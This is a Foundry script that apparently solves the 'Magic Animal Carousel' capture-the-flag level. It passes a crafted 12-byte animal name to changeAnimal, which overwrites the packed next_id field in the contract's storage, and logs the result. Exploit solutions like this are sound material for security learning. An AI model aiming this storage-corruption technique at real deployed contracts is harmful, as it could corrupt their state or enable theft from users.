// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import "forge-std/Script.sol";

interface IMagicAnimalCarousel {
    function currentCrateId() external view returns (uint256);
    function carousel(uint256 crateId) external view returns (uint256);
    function changeAnimal(string calldata animal, uint256 crateId) external;
}

contract SolveCarousel is Script {
    function run() external {
        address instance = vm.envAddress("LEVEL");

        IMagicAnimalCarousel carousel = IMagicAnimalCarousel(instance);

        uint256 currentCrateId = carousel.currentCrateId();
        console.log("currentCrateId:", currentCrateId);

        uint256 crateValue = carousel.carousel(currentCrateId);
        console.log("carousel[currentCrateId]:", crateValue);

        bytes memory animalBytes = new bytes(12);

        bytes10 prefix = bytes10("GoatGoatGo");
        bytes2 next_id = bytes2(uint16(1));
        animalBytes = abi.encodePacked(prefix, next_id);

        string memory animal = string(animalBytes);
        console.log("animal name (hex):");
        console.logBytes(animalBytes);

        vm.startBroadcast();

        carousel.changeAnimal(animal, 1);
        console.log("changeAnimal done");

        uint256 afterChange = carousel.carousel(currentCrateId);
        console.log("carousel[currentCrateId] after changeAnimal:", afterChange);
        console.log("next_id after changeAnimal:", (afterChange >> 160) & 0xFFFF);

        vm.stopBroadcast();
    }
}
